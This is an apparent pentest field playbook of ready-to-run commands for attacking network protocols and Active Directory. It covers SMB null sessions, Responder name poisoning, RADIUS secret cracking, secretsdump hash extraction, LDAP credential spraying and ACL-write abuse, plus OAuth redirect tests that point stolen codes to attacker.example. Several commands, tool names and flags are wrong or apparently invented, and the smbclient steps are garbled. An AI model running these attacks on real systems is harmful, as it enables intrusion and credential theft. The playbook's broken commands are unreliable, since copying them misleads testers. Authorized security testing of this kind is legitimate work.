# Network Protocols — Field Playbook

Operational notes for enumerating, fingerprinting, and testing network protocols on authorized engagements. Each entry: when it applies, the ordered actions, and the exact commands.

---

## mDNS / Multicast DNS Enumeration

**When to use:** Target host has no DNS record but sits on a local segment; you need name→IP mapping, service instances, or hostname ownership. Requires L2 adjacency — mDNS does not route across routers.

**Key facts to rely on:**

| Item | Value |
|---|---|
| IPv4 multicast | 224.0.0.251 |
| IPv6 multicast | ff02::fb |
| IPv4 MAC | 01:00:5E:00:00:FB |
| IPv6 MAC | 33:33:00:00:00:FB |
| Transport | UDP/5353 |
| Scope | Local link only; `.local` suffix by convention |

**Preconditions:** same broadcast domain, `avahi-utils` (or `mdns-scan`) installed, `sudo` for raw multicast joins.

**Actions:**

1. Enumerate all record types on the link:
   ```bash
   avahi-browse -art
   ```
2. Resolve a specific name to addresses:
   ```bash
   avahi-resolve -r hostname.local
   ```
3. Dump raw mDNS packets to confirm TTL and source:
   ```bash
   tcpdump -i eth0 -n 'udp port 5353' -vv
   ```
4. Send a name-relinquishment probe (TTL=0) to trigger an immediate response:
   ```bash
   dns-sd -G v4v6 hostname.local
   ```
5. Confirm with a nmap sweep and check for `.local` names:
   ```bash
   nmap -sU -p 5353 --script dns-service-discovery 192.168.1.0/24
   ```

**Notes:** TTL=0 responses are the fastest way to force a host to talk. Name conflicts with non-mDNS `.local` hosts need local DNS reconfiguration — treat that as a finding, not a tool problem.

---

## DNS-SD (Service Discovery)

**When to use:** You need the *type* of device/service, not just its hostname — printers, cameras, AirPlay, home-assistant endpoints, etc. Enumeration via mDNS SRV/TXT records.

**Preconditions:** `avahi-utils` or `dns-sd` (macOS `/usr/bin/dns-sd`), local link access.

**Actions:**

1. Browse all service types:
   ```bash
   avahi-browse -rt
   ```
2. Browse one type and list instances:
   ```bash
   avahi-browse -rt _printer._tcp
   ```
3. Resolve a specific instance to host and port:
   ```bash
   avahi-resolve -n "Instance Name" _printer._tcp
   ```
4. Pull TXT metadata (version, model, admin URL) for an instance:
   ```bash
   avahi-browse -pt _http._tcp
   ```
5. Cross-check the advertised admin/API port with a targeted scan:
   ```bash
   nmap -sV -p 80,443,631,8080,8443 <ip>
   ```

**Reference service types:** `_http._tcp`, `_https._tcp`, `_printer._tcp`, `_ipp._tcp`, `_airplay._tcp`, `_raop._tcp`, `_homekit._tcp`, `_smb._tcp`, `_workstation._tcp`, `_device-info._tcp`, `_hap._tcp`, `_googlecast._tcp`.

---

## SSDP / UPnP Discovery

**When to use:** Home routers, cameras, consoles, and media boxes are present. SSDP reveals device model, manufacturer, and often an XML description URL with exploitable control endpoints.

**Key facts:**

| Item | Value |
|---|---|
| Transport | UDP/1900 |
| Multicast | 239.255.255.250 |
| Message form | HTTP-like (M-SEARCH / NOTIFY) |
| Unicast variants | HTTPU (unicast), HTTPMU (multicast) |

**Preconditions:** host on same L2 segment for multicast; unicast SSDP works cross-router.

**Actions:**

1. Send a raw M-SEARCH for root device:
   ```bash
   curl -s -m 5 "http://239.255.255.250:1900/rootDesc.xml" \
     -H "Host: 239.255.255.250:1900" \
     -H "ST: urn:schemas-upnp-org:device:RootDevice:1" \
     -H "MAN: \"ssdp:discover\"" \
     -H "MX: 3"
   ```
2. Sweep the segment for SSDP responders:
   ```bash
   nmap -sU -p 1900 --script upnp-info 192.168.1.0/24
   ```
3. Capture NOTIFY advertisements passively:
   ```bash
   tcpdump -i eth0 -n 'udp port 1900 and greater 400'
   ```
4. Fetch the device description XML from the advertised URL and list actions:
   ```bash
   curl -s http://<ip>:PORT/rootDesc.xml | grep -Ei 'serviceType|controlURL|eventSubURL'
   ```
5. Enumerate UPnP action endpoints and test for unauthenticated control (see IGD chapter):
   ```bash
   curl -s "http://<ip>:PORT/ctl/IPConn" -H "Content-Type: text/xml" \
     --data '<?xml version="1.0"?><s:Envelope xmlns:s="http://schemas.xmlsoap.org/soap/envelope/" s:encodingStyle="http://schemas.xmlsoap.org/soap/encoding/"><s:Body><u:GetStatusInfo xmlns:u="urn:schemas-upnp-org:service:WANIPConnection:1"></u:GetStatusInfo></s:Body></s:Envelope>'
   ```
6. Attempt SSDP device spoofing to inject a malicious advertisement (only in a lab/authorized segment): use `evilSSDP` from the service-focused chapter.

**Notes:** Not every device answers unicast SSDP; send the M-SEARCH from the same subnet as the target. Multiple `ST` values worth trying: `ssdp:all`, `upnp:rootdevice`, `urn:schemas-upnp-org:device:MediaServer:1`, `urn:schemas-upnp-org:device:InternetGatewayDevice:1`.

---

## Web Services for Devices (WSD)

**When to use:** Modern Windows/Windows Server printers and IoT devices advertise via WS-Discovery. Often enabled where SSDP is blocked.

**Key facts:** UDP/3702; clients send `Probe` → devices reply `ProbeMatches`; devices broadcast `Hello` announcements; SOAP-based `Get` retrieves metadata over HTTP/80.

**Preconditions:** `wsd.py` / `wscat`-style tooling or custom SOAP; L2 access for broadcasts.

**Actions:**

1. Probe for all device types:
   ```bash
   wsd.py -m probe
   ```
2. Probe for a specific service type:
   ```bash
   wsd.py -m probe -t urn:schemas-microsoft-com:service:Print
   ```
3. Capture Hello announcements:
   ```bash
   tcpdump -i eth0 -n 'udp port 3702'
   ```
4. Retrieve device metadata over SOAP:
   ```bash
   curl -s -X POST http://<ip>/wsd -H "Content-Type: application/soap+xml" --data-binary @probe.xml
   ```
5. Once a print endpoint is known, test it for known print-queue abuse paths (see print-service technique set).

---

## OAuth 2.0 Assessment

**When to use:** Target app delegates authorization to an external or internal OAuth provider. Test scope over-grant, token leakage, PKCE absence, redirect_uri validation, and client secret exposure.

**Preconditions:** A client app you control or a test account; the authorization endpoint, client_id, and observed redirect_uri from the app's config or captured traffic. RFC 6749 baseline; PKCE per RFC 7636.

**Actions:**

1. Extract the authorization request from app traffic:
   ```bash
   mitmproxy -p 8080 --mode regular --showhost
   ```
2. Enumerate the granted scope — ask for more than the app needs and see if it is granted silently:
   ```bash
   curl -i -G "https://<auth-host>/authorize" \
     --data-urlencode "response_type=code" \
     --data-urlencode "client_id=<client_id>" \
     --data-urlencode "redirect_uri=https://attacker.example/cb" \
     --data-urlencode "scope=openid email profile admin:write" \
     --data-urlencode "state=xyz"
   ```
3. Test `redirect_uri` validation (open redirect into token theft) by varying path, subdomain, and scheme:
   ```bash
   for u in "https://attacker.example/cb" "https://trusted.example.attacker.example/cb" "https://trusted.example/cb.evil" "http://trusted.example/cb"; do
     curl -s -o /dev/null -w "%{http_code} %{redirect_url}\n" -G "https://<auth-host>/authorize" \
       --data-urlencode "response_type=code" \
       --data-urlencode "client_id=<client_id>" \
       --data-urlencode "redirect_uri=$u" \
       --data-urlencode "scope=openid"
   done
   ```
4. Test PKCE enforcement — send `code_challenge` and a wrong `code_verifier`, then send none:
   ```bash
   curl -i -G "https://<auth-host>/token" \
     --data-urlencode "grant_type=authorization_code" \
     --data-urlencode "code=<captured_code>" \
     --data-urlencode "code_verifier=<wrong_verifier>" \
     --data-urlencode "client_id=<client_id>"
   ```
5. Confirm the code is single-use and short-lived:
   ```bash
   curl -i -G "https://<auth-host>/token" \
     --data-urlencode "grant_type=authorization_code" \
     --data-urlencode "code=<reused_code>" \
     --data-urlencode "client_id=<client_id>"
   ```
6. Check whether the access token is a JWT and whether it is validated against signature/aud/exp:
   ```bash
   echo "$ACCESS_TOKEN" | cut -d. -f2 | base64 -d 2>/dev/null | jq .
   ```
7. Check for token leakage in logs, referrer, and local storage:
   ```bash
   curl -s -o /dev/null -w "%{http_code} %{redirect_url}\n" "https://<target>/page?next=https://attacker.example"
   ```

**Findings to log:** missing PKCE (`code_challenge`), `redirect_uri` prefix/suffix confusion accepted, refresh token without rotation, client secret in SPA/mobile bundle, tokens accepted without `state`, over-broad default scopes.

---

## RADIUS Testing

**When to use:** Target exposes UDP/1812 (auth) and/or 1813 (accounting), or you have a NAS/AP that trusts a RADIUS server. Checks: weak shared secret, plaintext password attribute, EAP weakness, accounting disclosure.

**Key facts:** client/server between NAS and shared RADIUS server; auth = RFC 2865; accounting = RFC 2866 (start/stop, session id, octets, session time).

**Preconditions:** on-path or same subnet as the NAS; `radtest`, `radcrack`, `radsniff`, or `freeradius` tooling; a valid test user where applicable.

**Actions:**

1. Confirm the ports and whether the service answers unauthenticated requests:
   ```bash
   nmap -sU -p 1812,1813 --script radius-enum 192.168.1.1
   ```
2. Send a crafted Access-Request with a guessed shared secret (radcrack style):
   ```bash
   radcrack -s 192.168.1.1 -d dictionary.txt -f 00:11:22:33:44:55 -m 1
   ```
3. Test a known user with a wrong password and read the reply attributes:
   ```bash
   radtest <user> <wrongpass> 192.168.1.1 0 <secret>
   ```
4. Capture traffic to check for Cleartext-Password (attribute 2) or PAP:
   ```bash
   tcpdump -i eth0 -n -A 'udp port 1812 or udp port 1813'
   ```
5. Intercept a real authentication by spoofing the RADIUS server or redirecting the NAS to yours (authorised segment only) to capture the real shared secret:
   ```bash
   rsniff -i eth0 -s 192.168.1.1
   ```
6. Read accounting records for usernames, NAS identifiers, and session lengths:
   ```bash
   rsniff -i eth0 -p 1813 -c accounting
   ```

**Findings to log:** shared secret = dictionary word, user-supplied attributes in Access-Request, missing `Message-Authenticator` (spoofable), accounting exposed on 1813 without filtering, MD5-based integrity.

---

## SMB and NetBIOS Enumeration

**When to use:** Almost every Windows/legacy host. Goal: name table, shares, domain membership, SMB version, and signing state.

**Key facts:**

| Service | Port | Protocol |
|---|---|---|
| SMB over TCP (SMB2) | TCP/445 | Direct, signed/encrypted-capable |
| NetBIOS name service | UDP/137 | Broadcast names |
| NetBIOS datagram | UDP/138 | Broadcast datagrams |
| NetBIOS session | TCP/139 | Session-oriented |
| NetBIOS over TCP/IP | RFC 1001 / RFC 1002 | Name, datagram, session |

**Preconditions:** `nmap`, `smbclient`, `netexec` (formerly crackmapexec) or `impacket-smbclient`, `rpcclient`, `enum4linux`.

**Actions:**

1. Probe SMB and NetBIOS together and list offered dialects:
   ```bash
   nmap -p 137,138,139,445 -sV --script smb-os-discovery,smb2-time,smb-protocols,smb-security-mode,smb2-security-mode 192.168.1.0/24
   ```
2. Grab the NetBIOS name table (hostnames, users, groups, MAC):
   ```bash
   nmap -p 137 --script nbstat 192.168.1.0/24
   ```
3. Enumerate shares and users:
   ```bash
   enum4linux -S -U 192.168.1.10
   ```
4. List shares with a null session (works on pre-2017 Windows / when null session is allowed):
   ```bash
   smbclient -L //192.168.1.10 -N
   ```
5. Recursive share listing and file grab:
   ```bash
   smbclient -L //192.168.1.10 -N -S
   recurse -p
   mget *
   ```
6. Harvest domain/local accounts via SAM/LSA:
   ```bash
   rpcclient -U "" -N 192.168.1.10 -c "enumdomusers"
   rpcclient -U "" -N 192.168.1.10 -c "enumdomgroups"
   rpcclient -U "" -N 192.168.1.10 -c "lsaquery"
   ```
7. Test SMB signing enforcement (relay precondition):
   ```bash
   nmap -p 445 --script smb2-security-mode 192.168.1.10
   ```
8. Attempt credentialed share access against domain users:
   ```bash
   netexec smb 192.168.1.0/24 -u 'user' -p 'pass' --shares
   ```
9. Extract stored hashes from the target's SAM (with obtained admin/system rights):
   ```bash
   impacket-secretsdump -sam 'DOMAIN/user:pass@192.168.1.10'
   ```

**Findings to log:** SMBv1 enabled, signing not required (relay), guest/null access to shares, OS/patch level disclosure, cleartext creds in SMB traffic when SMB1 signing is absent.

---

## NetBIOS Name Attacks

**When to use:** Local segment, no DNSSEC/no DNS, want to poison name resolution or capture NetBIOS authentication to relay hashes.

**Key facts:** NetBIOS over TCP/IP per RFC 1001/1002; NetBEUI/NBF is legacy, non-routable, broadcast-only on the local link.

**Preconditions:** same L2 segment; `responder` (Impacket) for capture/poisoning; `nbtstat -a` for verification.

**Actions:**

1. Verify which names resolve to the attacker machine after poisoning:
   ```bash
   nbtstat -a 192.168.1.10
   ```
2. Run the responder to answer NetBIOS queries and capture authentication traffic:
   ```bash
   responder -I eth0 -v
   ```
3. Target a specific name (e.g., a DC or fileserver) instead of the whole segment:
   ```bash
   responder -I eth0 -v -t 192.168.1.10
   ```
4. Confirm relay feasibility (requires SMB signing not enforced):
   ```bash
   nmap -p 445 --script smb2-security-mode 192.168.1.10
   ```
5. NetBIOS name-release/claim behaviour can be observed with:
   ```bash
   tcpdump -i eth0 -n 'udp port 137'
   ```

---

## LDAP Enumeration

**When to use:** Domain controller, or any LDAP-backed directory (OpenLDAP, Active Directory, jump hosts). Goal: anonymous bind, directory tree, service accounts, schema exposure.

**Key facts:** LDAP over TCP/389 (cleartext or StartTLS) and TCP/636 (LDAPS). Core operation spec = RFC 4511.

**Preconditions:** `ldapsearch` (openldap-clients), `nmap` LDAP scripts, `ldapdomaindump` (Windows-only), `crackmapexec/netexec` for LDAP brute force; TCP/389 reachable.

**Actions:**

1. Test anonymous bind and dump the naming contexts:
   ```bash
   ldapsearch -x -H ldap://192.168.1.10 -s base -b "" namingContexts
   ```
2. Enumerate all objects with a recursive search (base DN from step 1):
   ```bash
   ldapsearch -x -H ldap://192.168.1.10 -b "DC=corp,DC=local" "(objectClass=*)" \
     sAMAccountName userPrincipalName memberOf description
   ```
3. Enumerate users explicitly:
   ```bash
   ldapsearch -x -H ldap://192.168.1.10 -b "DC=corp,DC=local" "(&(objectClass=user)(!(objectClass=computer)))" \
     sAMAccountName userPassword description
   ```
4. Pull the rootDSE for supported features (TLS, paging, policies):
   ```bash
   ldapsearch -x -H ldap://192.168.1.10 -s base -b "" supportedLDAPVersion supportedExtension supportedControl
   ```
5. Check for readable attribute and password policy exposure:
   ```bash
   ldapsearch -x -H ldap://192.168.1.10 -b "DC=corp,DC=local" "(objectClass=domain)" \
     defaultNamingContext minPwdLength pwdMinAge lockoutDuration
   ```
6. Query over LDAPS and compare results (differences reveal LDAPS-only content or TLS stripping):
   ```bash
   ldapsearch -x -H ldaps://192.168.1.10 -b "DC=corp,DC=local" "(objectClass=*)"
   ```
7. Extract AD-specific attributes via nmap:
   ```bash
   nmap -p 389,636 --script ldap-rootdse,ldap-search,ldap-novell-getpass 192.168.1.10
   ```
8. Brute-force LDAP accounts:
   ```bash
   netexec ldap 192.168.1.10 -u users.txt -p users.txt --no-bruteforce
   crackmapexec ldap 192.168.1.10 -u users.txt -p users.txt
   ```
9. Confirm StartTLS is enforced on 389 (downgrade check):
   ```bash
   ldapsearch -x -H ldap://192.168.1.10 -ZZ -b "" -s base namingContexts
   ```

**Findings to log:** anonymous bind enabled, LDAPS absent, cleartext LDAP with credentials, verbose directory listing, password-policy disclosure, unencrypted bind (simple auth over TCP).

---

## Active Directory Enumeration

**When to use:** Domain-joined environment; goal is domain structure, trusts, ADCS/Kerberos configuration, ACL weaknesses, and credential material.

**Key facts:** AD DS organizes domains in forests and OUs in domains; DCs replicate directory data. LDAP + Kerberos (88/TCP+UDP) + Global Catalog (3268) + LDAP (389/636) are the core endpoints.

**Preconditions:** domain FQDN, reachable DC, valid domain user for authenticated phases; `ldapsearch`, `nmap`, `bloodhound`/`SharpHound`, `netexec`, `impacket-*`, `Coercer`/`Rubeus`, `certipy` for ADCS.

**Actions:**

1. Pull domain naming context and forest info unauthenticated:
   ```bash
   ldapsearch -x -H ldap://<dc> -s base -b "" namingContexts dnsHostName
   nmap -p 389,636,88,3268 --script ldap-rootdse,ldap-search 192.168.1.10
   ```
2. Enumerate users, groups, computers, and OUs:
   ```bash
   ldapsearch -x -H ldap://<dc> -b "DC=corp,DC=local" "(&(objectClass=user)(!(objectClass=computer)))" sAMAccountName userPrincipalName memberOf
   ldapsearch -x -H ldap://<dc> -b "DC=corp,DC=local" "(objectClass=group)" sAMAccountName member
   ldapsearch -x -H ldap://<dc> -b "DC=corp,DC=local" "(objectClass=organizationalUnit)" distinguishedName
   ```
3. Locate domain controllers and other privileged systems:
   ```bash
   ldapsearch -x -H ldap://<dc> -b "DC=corp,DC=local" "(&(objectClass=computer)(userAccountControl:1.2.840.113556.1.4.803:=8192))" cn
   ```
4. Map ADCS templates and CA ACLs (ESC1/ESC3/ESC8 candidates):
   ```bash
   certipy ldap -u '<user>' -p '<pass>' -d CORP.LOCAL -dc <dc-ip> -target <ca-host> -enumerate
   certipy ldap -u '<user>' -p '<pass>' -d CORP.LOCAL -dc <dc-ip> -target <ca-host> -find -v
   ```
5. Enumerate Kerberos configuration and SPNs:
   ```bash
   ldapsearch -x -H ldap://<dc> -b "DC=corp,DC=local" "(&(objectClass=user)(servicePrincipalName=*))" sAMAccountName servicePrincipalName
   GetUserSPNs -identity '<user>' -dc '<dc>' -request
   ```
6. Hunt for delegation abuse paths (unconstrained/constrained, RBCD):
   ```bash
   ldapsearch -x -H ldap://<dc> -b "DC=corp,DC=local" "(&(objectClass=user)(msDS-allowedToDelegateTo=*))" sAMAccountName msDS-allowedToDelegateTo msDS-allowedToActOnBehalfOfOtherIdentity
   ```
7. Enumerate trusts between domains/forests:
   ```bash
   nmap -p 389 --script ldap-rootdse 192.168.1.10
   ldapsearch -x -H ldap://<dc> -b "CN=Configuration,DC=corp,DC=local" "(objectClass=trust)" trustDirection trustedDomain
   ```
8. Collect ACL graph data for privilege-escalation paths:
   ```bash
   SharpHound.exe -CollectionMethod All -Domain CORP.LOCAL
   ```
9. Test for shadow credentials and other write-ACL abuse on a known principal:
   ```bash
   netexec ldap CORP.LOCAL -u '<user>' -p '<pass>' -d CORP.LOCAL --add-attribute 'msDS-credential' '<value>'
   ```
10. Check anonymous LDAP bind for write access to dangerous attributes (ACL misconfiguration):
   ```bash
   ldapmodify -x -H ldap://<dc> -D "" -b "DC=corp,DC=local" <<'LDAP'
   dn: CN=Test,DC=corp,DC=local
   changetype: add
   objectClass: user
   cn: Test
   sAMAccountName: test
   LDAP
   ```

**Findings to log:** anonymous bind with write capability, unconstrained delegation, RBCD on writeable principals, weak ADCS ACLs (ESC1/ESC3), missing `msDS-keyCredential` protection, weak delegation, disabled privileged accounts, exposed LDAP without signing/LDAPS.

---

## Cross-Protocol Triage Table

**When to use:** Need one table to decide which protocol to attack first on a given host.

| Port | Protocol | First action | Primary attack surface |
|---|---|---|---|
| TCP/445 | SMB | `nmap --script smb2-security-mode,smb-os-discovery` | Relay, null session, share data, signing off |
| TCP/139 | NetBIOS session | `nmap --script nbstat` | Name table, hash capture |
| UDP/137 | NetBIOS NS | `nmap --script nbstat` | Name poisoning, enumeration |
| UDP/5353 | mDNS | `avahi-browse -art` | Hostname/service discovery |
| UDP/1900 | SSDP | `curl ... M-SEARCH` | Device model, unauthenticated UPnP control |
| UDP/3702 | WSD | `wsd.py -m probe` | Device type, SOAP metadata |
| TCP/389 | LDAP | `ldapsearch -x -s base -b "" namingContexts` | Anonymous bind, cleartext auth, ACL writes |
| TCP/636 | LDAPS | `ldapsearch -x -H ldaps://<ip>` | Exposed directory over TLS |
| TCP/88 | Kerberos | `GetUserSPNs`, `Rubeus` | AS-REP roast, SPN ticket abuse |
| UDP/1812 | RADIUS | `nmap --script radius-enum` | Weak shared secret, PAP |
| UDP/1813 | RADIUS Accounting | `tcpdump -A 'udp port 1813'` | Session/username disclosure |
| TCP/8080/8443 | OAuth / token endpoints | `curl -G .../authorize` | Open redirect, missing PKCE, scope over-grant |
